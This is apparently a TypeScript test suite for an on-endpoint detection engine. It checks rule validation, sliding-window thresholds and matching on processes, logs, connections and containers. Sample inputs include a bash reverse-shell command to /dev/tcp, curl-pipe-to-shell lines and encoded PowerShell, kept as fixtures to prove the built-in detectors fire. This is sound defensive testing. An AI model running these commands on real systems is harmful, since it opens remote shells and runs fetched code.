/**
 * Agent Pre-Detection Tests
 *
 * Exercises agent/exsiem-predetect.js — the local, offline-capable detection
 * engine that evaluates detection rules ON THE ENDPOINT against new processes
 * and tailed log lines — with a fully injected clock so thresholded sliding
 * windows are deterministic:
 *  - rule validation (valid/invalid; malformed rejected, not thrown)
 *  - compile + eval: any/all modes, regex/contains/equals matchers, nocase
 *  - process vs log targeting (a rule only fires against its own stream)
 *  - thresholded windows: fires at the Nth match inside the window, not before;
 *    resets after firing; old matches expire past the window
 *  - the 11 built-in process rules still catch the classic payloads
 *  - merge order: default built-ins + inline + server rules
 *  - event shape + severity→level mapping + mitre + who passthrough
 *  - no feedback loop (the engine's own 'pre-detection' output is not re-evaluated)
 *  - cap enforcement (rule count)
 *
 * Same standalone style as tests/agent-threatscan.test.ts.
 */

import { createRequire } from "module";

const requireCjs = createRequire(import.meta.url);
const {
  createPreDetect,
  validateDetectionRule,
  severityToLevel,
  DEFAULT_PROCESS_RULES,
} = requireCjs("../agent/exsiem-predetect.js");

let passed = 0;
let failed = 0;
const failures: string[] = [];

function assert(cond: boolean, name: string) {
  if (cond) { passed++; process.stdout.write(`  ✅ ${name}\n`); }
  else { failed++; failures.push(name); process.stdout.write(`  ❌ ${name}\n`); }
}
function section(n: string) { console.log(`\n── ${n} ──`); }

// A controllable clock for threshold-window tests.
function makeClock(start = 1_000_000) {
  let t = start;
  return { now: () => t, advance: (ms: number) => { t += ms; } };
}

// ── Rule validation ───────────────────────────────────────────────────────────
section("Rule validation");
assert(validateDetectionRule({ id: "r", name: "R", target: "process", match: { any: [{ field: "cmd", contains: "x" }] } }).ok, "minimal process rule accepted");
assert(validateDetectionRule({ id: "r", name: "R", target: "log", match: { all: [{ field: "line", regex: "a" }, { field: "source", equals: "auth" }] } }).ok, "log rule with all + mixed matchers accepted");
assert(validateDetectionRule({ id: "r", name: "R", severity: "critical", target: "log", mitre: "T1110", match: { any: [{ field: "line", contains: "x" }] }, threshold: { count: 5, windowSecs: 60 } }).ok, "thresholded rule + mitre accepted");
assert(!validateDetectionRule({ name: "R", target: "process", match: { any: [{ field: "cmd", contains: "x" }] } }).ok, "missing id rejected");
assert(!validateDetectionRule({ id: "r", name: "R", target: "bogus", match: { any: [{ field: "cmd", contains: "x" }] } }).ok, "bad target rejected");
assert(!validateDetectionRule({ id: "r", name: "R", target: "process", match: { any: [{ field: "line", contains: "x" }] } }).ok, "field not valid for target rejected");
assert(!validateDetectionRule({ id: "r", name: "R", target: "process", match: { any: [{ field: "cmd" }] } }).ok, "condition without matcher rejected");
assert(!validateDetectionRule({ id: "r", name: "R", target: "process", match: { any: [{ field: "cmd", contains: "x", regex: "y" }] } }).ok, "two matchers rejected");
assert(!validateDetectionRule({ id: "r", name: "R", target: "process", match: { any: [{ field: "cmd", regex: "(" }] } }).ok, "invalid regex rejected (not thrown)");
assert(!validateDetectionRule({ id: "r", name: "R", target: "process", match: { any: [], } }).ok, "empty condition array rejected");
assert(!validateDetectionRule({ id: "r", name: "R", target: "process", match: { any: [{ field: "cmd", contains: "x" }], all: [{ field: "cmd", contains: "y" }] } }).ok, "both any and all rejected");
assert(!validateDetectionRule({ id: "r", name: "R", target: "log", match: { any: [{ field: "line", contains: "x" }] }, threshold: { count: 0, windowSecs: 60 } }).ok, "threshold.count < 1 rejected");
assert(!validateDetectionRule({ id: "r", name: "R", target: "process", mitre: "bogus", match: { any: [{ field: "cmd", contains: "x" }] } }).ok, "bad mitre rejected");
assert(!validateDetectionRule("nope").ok, "non-object rejected");
assert(severityToLevel("critical") === "error" && severityToLevel("medium") === "warn" && severityToLevel("low") === "info", "severity→level mapping");

// ── Compile + eval: any/all, matchers, nocase ─────────────────────────────────
section("Eval: any/all, regex/contains/equals, nocase");
{
  const eng = createPreDetect({});
  eng.load({ includeDefaults: false, rules: [
    { id: "any-rule", name: "any rule", target: "process", severity: "high", match: { any: [
      { field: "cmd", contains: "nmap" }, { field: "user", equals: "root" },
    ] } },
    { id: "all-rule", name: "all rule", target: "process", severity: "medium", match: { all: [
      { field: "cmd", regex: "curl" }, { field: "cmd", contains: "evil.sh" },
    ] } },
    { id: "nocase-rule", name: "nocase", target: "process", severity: "low", match: { any: [
      { field: "cmd", contains: "MALWARE", nocase: true },
    ] } },
  ] });
  assert(eng.evalProcess({ pid: 1, cmd: "nmap -sS 10.0.0.1", user: "alice" }).length === 1, "any: one condition matches → fire");
  assert(eng.evalProcess({ pid: 2, cmd: "ls -la", user: "root" }).length === 1, "any: other condition (user) matches → fire");
  assert(eng.evalProcess({ pid: 3, cmd: "ls -la", user: "alice" }).length === 0, "any: neither matches → no fire");
  assert(eng.evalProcess({ pid: 4, cmd: "curl http://x/evil.sh", user: "z" }).length === 1, "all: both conditions match → fire");
  assert(eng.evalProcess({ pid: 5, cmd: "curl http://x/ok.sh", user: "z" }).length === 0, "all: only one matches → no fire");
  assert(eng.evalProcess({ pid: 6, cmd: "run MaLwArE.bin", user: "z" }).some((e: any) => e.metadata.ruleId === "nocase-rule"), "nocase substring matches mixed case");
}

// ── Process vs log targeting ──────────────────────────────────────────────────
section("Targeting: process vs log");
{
  const eng = createPreDetect({});
  eng.load({ includeDefaults: false, rules: [
    { id: "p", name: "p", target: "process", severity: "high", match: { any: [{ field: "cmd", contains: "boom" }] } },
    { id: "l", name: "l", target: "log", severity: "high", match: { any: [{ field: "line", contains: "boom" }] } },
  ] });
  const procEvents = eng.evalProcess({ pid: 1, cmd: "boom", user: "x" });
  assert(procEvents.length === 1 && procEvents[0].metadata.ruleId === "p", "process eval only fires process rule");
  const logEvents = eng.evalLog({ line: "boom happened", source: "auth" });
  assert(logEvents.length === 1 && logEvents[0].metadata.ruleId === "l", "log eval only fires log rule");
}

// ── Thresholded sliding window ────────────────────────────────────────────────
section("Thresholded window (brute force)");
{
  const clock = makeClock();
  const eng = createPreDetect({ now: clock.now });
  eng.load({ includeDefaults: false, rules: [
    { id: "bf", name: "brute force", target: "log", severity: "high", mitre: "T1110",
      match: { any: [{ field: "line", contains: "Failed password" }] }, threshold: { count: 5, windowSecs: 60 } },
  ] });
  const feed = () => eng.evalLog({ line: "Failed password for root", source: "auth" });
  let firedBefore = 0;
  for (let i = 0; i < 4; i++) firedBefore += feed().length;
  assert(firedBefore === 0, "does not fire before the threshold (first 4)");
  const fifth = feed();
  assert(fifth.length === 1, "fires exactly at the Nth (5th) match within the window");
  assert(fifth[0].metadata.count === 5 && fifth[0].metadata.windowSecs === 60, "fired event carries count + windowSecs");
  // After firing the window resets: 4 more do not fire again.
  let afterReset = 0;
  for (let i = 0; i < 4; i++) afterReset += feed().length;
  assert(afterReset === 0, "resets after firing (needs another N to re-fire)");
  assert(feed().length === 1, "re-fires on the next Nth match");

  // Window expiry: 4 matches, advance past the window, then matches restart.
  const clock2 = makeClock();
  const eng2 = createPreDetect({ now: clock2.now });
  eng2.load({ includeDefaults: false, rules: [
    { id: "bf2", name: "bf2", target: "log", severity: "high", match: { any: [{ field: "line", contains: "x" }] }, threshold: { count: 3, windowSecs: 10 } },
  ] });
  const feed2 = () => eng2.evalLog({ line: "x", source: "auth" });
  feed2(); feed2(); // 2 in window
  clock2.advance(11_000); // window elapsed — the 2 expire
  assert(feed2().length === 0 && feed2().length === 0, "matches older than the window expire (no premature fire)");
  assert(feed2().length === 1, "fires once 3 land within a fresh window");
}

// ── Built-in defaults catch the classic payloads ──────────────────────────────
section("Default built-in process rules");
{
  const eng = createPreDetect({});
  const summary = eng.load({ rules: [] }); // defaults only
  assert(summary.ruleCount === DEFAULT_PROCESS_RULES.length, "all built-in defaults compiled");
  const encoded = eng.evalProcess({ pid: 1, cmd: "powershell -enc " + "A".repeat(60), user: "x" });
  assert(encoded.length === 1 && encoded[0].metadata.ruleId === "builtin-ps-encoded", "encoded PowerShell caught");
  assert(eng.evalProcess({ pid: 2, cmd: "curl http://x | sh", user: "x" }).some((e: any) => e.metadata.ruleId === "builtin-curl-pipe-sh"), "curl|sh caught");
  assert(eng.evalProcess({ pid: 3, cmd: "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", user: "x" }).some((e: any) => e.metadata.ruleId === "builtin-reverse-shell"), "reverse shell caught");
  assert(eng.evalProcess({ pid: 4, cmd: "cat /etc/passwd", user: "x" }).length === 0, "benign process does not fire");
}

// ── Merge: defaults + inline + server ─────────────────────────────────────────
section("Rule merge (defaults + inline + server)");
{
  const eng = createPreDetect({});
  const serverRule = { id: "srv", name: "server rule", target: "process", severity: "high", match: { any: [{ field: "cmd", contains: "srv-bad" }] } };
  const inlineRule = { id: "inl", name: "inline rule", target: "process", severity: "high", match: { any: [{ field: "cmd", contains: "inl-bad" }] } };
  const summary = eng.load({ rules: [serverRule, inlineRule] });
  assert(summary.ruleCount === DEFAULT_PROCESS_RULES.length + 2, "defaults + inline + server all compiled");
  assert(eng.evalProcess({ pid: 1, cmd: "srv-bad", user: "x" }).length === 1, "server rule fires");
  assert(eng.evalProcess({ pid: 2, cmd: "inl-bad", user: "x" }).length === 1, "inline rule fires");
  assert(eng.evalProcess({ pid: 3, cmd: "powershell -enc " + "A".repeat(60), user: "x" }).length === 1, "built-in still fires alongside added rules");
  // A disabled server rule is skipped.
  const eng2 = createPreDetect({});
  eng2.load({ includeDefaults: false, rules: [{ ...serverRule, enabled: false }] });
  assert(eng2.evalProcess({ pid: 1, cmd: "srv-bad", user: "x" }).length === 0, "enabled:false rule is not loaded");
}

// ── Connection target (network monitor) ───────────────────────────────────────
section("Connection target: evalConnection + rule fields");
{
  assert(validateDetectionRule({ id: "c", name: "C", target: "connection", match: { any: [{ field: "remotePort", equals: "4444" }] } }).ok, "connection rule with remotePort field accepted");
  assert(validateDetectionRule({ id: "c", name: "C", target: "connection", match: { all: [{ field: "process", contains: "powershell" }, { field: "direction", equals: "outbound" }] } }).ok, "connection rule (process + direction, all) accepted");
  assert(!validateDetectionRule({ id: "c", name: "C", target: "connection", match: { any: [{ field: "cmd", contains: "x" }] } }).ok, "process field on connection target rejected");

  const eng = createPreDetect({});
  eng.load({ includeDefaults: false, rules: [
    { id: "c2-port", name: "C2 port 4444", target: "connection", severity: "critical", mitre: "T1571",
      match: { any: [{ field: "remotePort", equals: "4444" }] } },
    { id: "bad-cidr", name: "Bad CIDR", target: "connection", severity: "high",
      match: { any: [{ field: "remoteIp", regex: "^203\\.0\\.113\\." }] } },
    { id: "ps-out", name: "PowerShell outbound", target: "connection", severity: "high",
      match: { all: [{ field: "process", contains: "powershell", nocase: true }, { field: "direction", equals: "outbound" }] } },
  ] });
  const summary = eng.load({ includeDefaults: false, rules: [
    { id: "c2-port", name: "C2 port 4444", target: "connection", severity: "critical", match: { any: [{ field: "remotePort", equals: "4444" }] } },
  ] });
  assert(summary.connectionRuleCount === 1, "load summary reports connectionRuleCount");

  eng.load({ includeDefaults: false, rules: [
    { id: "c2-port", name: "C2 port 4444", target: "connection", severity: "critical", mitre: "T1571", match: { any: [{ field: "remotePort", equals: "4444" }] } },
    { id: "bad-cidr", name: "Bad CIDR", target: "connection", severity: "high", match: { any: [{ field: "remoteIp", regex: "^203\\.0\\.113\\." }] } },
    { id: "ps-out", name: "PowerShell outbound", target: "connection", severity: "high", match: { all: [{ field: "process", contains: "powershell", nocase: true }, { field: "direction", equals: "outbound" }] } },
  ] });
  const portHit = eng.evalConnection({ remoteIp: "198.51.100.7", remotePort: 4444, localPort: 55001, proto: "tcp", direction: "outbound", process: "nc", pid: 900, state: "ESTABLISHED" });
  assert(portHit.length === 1 && portHit[0].metadata.ruleId === "c2-port", "numeric remotePort matches equals '4444' (matcher stringifies)");
  assert(portHit[0].metadata.remoteIp === "198.51.100.7" && portHit[0].metadata.remotePort === 4444 && portHit[0].metadata.direction === "outbound", "connection event carries remote endpoint + direction");
  assert(portHit[0].metadata.target === "connection" && portHit[0].metadata.mitre === "T1571", "connection event target + mitre");
  assert(eng.evalConnection({ remoteIp: "203.0.113.9", remotePort: 443, direction: "outbound", proto: "tcp", process: "curl", pid: 1 }).some((e: any) => e.metadata.ruleId === "bad-cidr"), "remoteIp regex (CIDR) matches");
  const ps = eng.evalConnection({ remoteIp: "8.8.8.8", remotePort: 443, direction: "outbound", proto: "tcp", process: "powershell.exe", pid: 2 });
  assert(ps.some((e: any) => e.metadata.ruleId === "ps-out"), "process contains powershell + outbound (all) matches");
  assert(eng.evalConnection({ remoteIp: "8.8.8.8", remotePort: 443, direction: "listen", proto: "tcp", process: "powershell.exe", pid: 3 }).every((e: any) => e.metadata.ruleId !== "ps-out"), "listen direction does not satisfy the outbound 'all' rule");
  assert(eng.evalConnection({ remoteIp: "8.8.8.8", remotePort: 443, direction: "outbound", proto: "tcp", process: "chrome", pid: 4 }).length === 0, "benign connection does not fire any connection rule");
  // A process rule must not fire on a connection eval (targeting isolation).
  const eng2 = createPreDetect({});
  eng2.load({ includeDefaults: false, rules: [{ id: "p", name: "p", target: "process", match: { any: [{ field: "cmd", contains: "nc" }] } }] });
  assert(eng2.evalConnection({ remoteIp: "8.8.8.8", remotePort: 4444, direction: "outbound", proto: "tcp", process: "nc", pid: 5 }).length === 0, "process-target rule does not fire on evalConnection");
}

// ── Container target (Docker runtime monitor) ─────────────────────────────────
section("Container target: evalContainer + rule fields");
{
  assert(validateDetectionRule({ id: "k", name: "K", target: "container", match: { any: [{ field: "image", regex: "^attacker/" }] } }).ok, "container rule with image field accepted");
  assert(validateDetectionRule({ id: "k", name: "K", target: "container", match: { all: [{ field: "privileged", equals: "true" }, { field: "mountsSock", equals: "true" }] } }).ok, "container rule (privileged + mountsSock, all) accepted");
  assert(!validateDetectionRule({ id: "k", name: "K", target: "container", match: { any: [{ field: "remoteIp", contains: "x" }] } }).ok, "connection field on container target rejected");

  const eng = createPreDetect({});
  const summary = eng.load({ includeDefaults: false, rules: [
    { id: "img", name: "Untrusted image", target: "container", severity: "high", match: { any: [{ field: "image", regex: "^attacker/" }] } },
  ] });
  assert(summary.containerRuleCount === 1, "load summary reports containerRuleCount");

  eng.load({ includeDefaults: false, rules: [
    { id: "img", name: "Untrusted image", target: "container", severity: "high", match: { any: [{ field: "image", regex: "^attacker/" }] } },
    { id: "priv", name: "Privileged", target: "container", severity: "critical", mitre: "T1610", match: { any: [{ field: "privileged", equals: "true" }] } },
    { id: "sock", name: "Docker sock mounted", target: "container", severity: "critical", match: { any: [{ field: "mountsSock", equals: "true" }] } },
  ] });
  const container = { image: "attacker/tool:latest", imageId: "sha256:abc", name: "bad", containerId: "c1", command: "/x", ports: "", privileged: true, hostNetwork: false, hostPid: false, rootUser: true, mountsSock: true, capabilities: ["SYS_ADMIN"], state: "running", runtime: "docker" };
  const hits = eng.evalContainer(container).map((e: any) => e.metadata.ruleId).sort();
  assert(hits.includes("img"), "image regex matches the container image");
  assert(hits.includes("priv"), "privileged===true matches equals 'true' (boolean stringified)");
  assert(hits.includes("sock"), "mountsSock===true matches equals 'true'");
  const privHit = eng.evalContainer(container).find((e: any) => e.metadata.ruleId === "priv");
  assert(privHit.metadata.target === "container" && privHit.metadata.containerId === "c1" && privHit.metadata.image === "attacker/tool:latest", "container event carries target + containerId + image");
  assert(privHit.metadata.privileged === "true" && privHit.metadata.mountsSock === "true", "container event metadata carries stringified security booleans");
  // A hardened non-root, non-privileged container fires nothing.
  assert(eng.evalContainer({ image: "distroless/base", name: "ok", containerId: "c2", privileged: false, hostNetwork: false, hostPid: false, rootUser: false, mountsSock: false, capabilities: [], state: "running", runtime: "docker" }).length === 0, "hardened container matches no container rule");
  // A process-target rule must not fire on a container eval (targeting isolation).
  const eng2 = createPreDetect({});
  eng2.load({ includeDefaults: false, rules: [{ id: "p", name: "p", target: "process", match: { any: [{ field: "cmd", contains: "x" }] } }] });
  assert(eng2.evalContainer({ image: "x", name: "n", containerId: "c3", privileged: true }).length === 0, "process-target rule does not fire on evalContainer");
}

// ── Malformed rules rejected, not thrown ──────────────────────────────────────
section("Malformed rule handling");
{
  const warns: string[] = [];
  const eng = createPreDetect({ log: (m: string) => warns.push(m) });
  const summary = eng.load({ includeDefaults: false, rules: [
    { id: "good", name: "good", target: "process", match: { any: [{ field: "cmd", contains: "x" }] } },
    { id: "bad", name: "bad", target: "process", match: { any: [{ field: "cmd", regex: "(" }] } },
    "not-an-object",
    { id: "good", name: "dup", target: "process", match: { any: [{ field: "cmd", contains: "y" }] } },
  ] });
  assert(summary.ruleCount === 1, "only the one valid rule compiled");
  assert(summary.warnings.length >= 2, "malformed + duplicate produce warnings, no throw");
}

// ── Event shape + severity + mitre + who ──────────────────────────────────────
section("Event shape");
{
  const eng = createPreDetect({});
  eng.load({ includeDefaults: false, rules: [
    { id: "shape", name: "Shape rule", target: "process", severity: "critical", mitre: "T1059.001",
      match: { any: [{ field: "cmd", contains: "danger" }] } },
  ] });
  const [ev] = eng.evalProcess({ pid: 42, cmd: "danger --now", user: "root" }, { who: "auditd:root" });
  assert(ev.source === "pre-detection", "event source is 'pre-detection'");
  assert(ev.category === "detection", "event category is 'detection'");
  assert(ev.level === "error", "critical severity maps to level error");
  assert(ev.metadata.ruleId === "shape" && ev.metadata.ruleName === "Shape rule", "metadata carries ruleId + ruleName");
  assert(ev.metadata.severity === "critical" && ev.metadata.mitre === "T1059.001", "metadata carries severity + mitre");
  assert(ev.metadata.pid === 42 && ev.metadata.user === "root", "metadata carries pid + user for process target");
  assert(typeof ev.metadata.matchedOn === "string" && ev.metadata.matchedOn.includes("danger"), "metadata carries matchedOn (truncated)");
  assert(ev.metadata.who === "auditd:root", "who is passed through when provided");
  const [lev] = (() => {
    eng.load({ includeDefaults: false, rules: [{ id: "lg", name: "lg", target: "log", severity: "medium", match: { any: [{ field: "line", contains: "z" }] } }] });
    return eng.evalLog({ line: "zzz", source: "syslog:1.2.3.4" });
  })();
  assert(lev.level === "warn" && lev.metadata.sourceLog === "syslog:1.2.3.4", "log event carries sourceLog + warn level for medium");
}

// ── No feedback loop ──────────────────────────────────────────────────────────
section("Feedback-loop guard");
{
  const eng = createPreDetect({});
  eng.load({ includeDefaults: false, rules: [
    { id: "greedy", name: "greedy", target: "log", severity: "high", match: { any: [{ field: "line", contains: "Pre-detection" }] } },
  ] });
  // A line from the engine's own output source must never be re-evaluated.
  assert(eng.evalLog({ line: "Pre-detection: greedy [auth]", source: "pre-detection" }).length === 0, "engine's own 'pre-detection' output is not re-evaluated");
  // But the same content from a real log source would match (proving the guard is on source, not content).
  assert(eng.evalLog({ line: "Pre-detection: greedy [auth]", source: "auth" }).length === 1, "same content from a real source still evaluates");
}

// ── Cap enforcement ───────────────────────────────────────────────────────────
section("Cap enforcement");
{
  const eng = createPreDetect({ maxRules: 5 });
  const many = [];
  for (let i = 0; i < 50; i++) many.push({ id: "r" + i, name: "r" + i, target: "process", match: { any: [{ field: "cmd", contains: "c" + i }] } });
  const summary = eng.load({ includeDefaults: false, rules: many });
  assert(summary.ruleCount === 5, "rule count capped at maxRules");
  assert(summary.warnings.some((w: string) => /truncated/.test(w)), "cap truncation is warned");
}

// ── Lineage / exec fields (process-exec stream) ───────────────────────────────
section("Lineage / exec fields");
{
  // A lineage rule: a child of winword.exe running powershell (classic macro
  // → LOLBin). Uses the new ppid/parentName/exe/cwd process fields.
  const eng = createPreDetect({});
  const summary = eng.load({ includeDefaults: false, rules: [
    { id: "office-spawn-ps", name: "Office spawns PowerShell", severity: "critical", target: "process",
      match: { all: [
        { field: "parentName", equals: "winword.exe", nocase: true },
        { field: "cmd", contains: "powershell", nocase: true },
      ] } },
  ] });
  assert(summary.warnings.length === 0, "lineage rule (parentName + cmd) validates");

  const fired = eng.evalProcess({ pid: 42, ppid: 7, cmd: "powershell -enc AAAA", user: "alice", parentName: "winword.exe", exe: "C:/pwsh.exe", cwd: "C:/Users/alice" });
  assert(fired.length === 1, "lineage rule fires: winword.exe -> powershell");
  assert(fired[0].metadata.parentName === "winword.exe", "detection metadata carries parentName");
  assert(fired[0].metadata.ppid === 7, "detection metadata carries ppid");
  assert(fired[0].metadata.exe === "C:/pwsh.exe", "detection metadata carries exe");
  assert(fired[0].metadata.cwd === "C:/Users/alice", "detection metadata carries cwd");

  // Same command line, but parent is a normal shell -> the ALL rule must NOT fire.
  const noFire = eng.evalProcess({ pid: 43, ppid: 9, cmd: "powershell -enc AAAA", user: "alice", parentName: "explorer.exe" });
  assert(noFire.length === 0, "lineage rule does NOT fire when parent isn't winword.exe");

  // A rule on exe alone still matches the exec stream (fields are additive/optional).
  const eng2 = createPreDetect({});
  eng2.load({ includeDefaults: false, rules: [
    { id: "exe-tmp", name: "exec from /tmp", severity: "medium", target: "process",
      match: { any: [{ field: "exe", regex: "^/tmp/" }] } },
  ] });
  assert(eng2.evalProcess({ pid: 50, cmd: "/tmp/x foo", exe: "/tmp/x" }).length === 1, "rule on exe field matches");
  assert(eng2.evalProcess({ pid: 51, cmd: "/bin/ls", exe: "/bin/ls" }).length === 0, "non-matching exe does not fire");
}

// ── Summary ────────────────────────────────────────────────────────────────────
console.log("\n═══════════════════════════════════════════════════");
console.log(`  Agent pre-detection tests: ${passed} passed, ${failed} failed`);
console.log("═══════════════════════════════════════════════════\n");
if (failed > 0) {
  console.log("Failures:\n" + failures.map((f) => `  - ${f}`).join("\n"));
  process.exit(1);
}
console.log("✅ All agent pre-detection tests passed!");
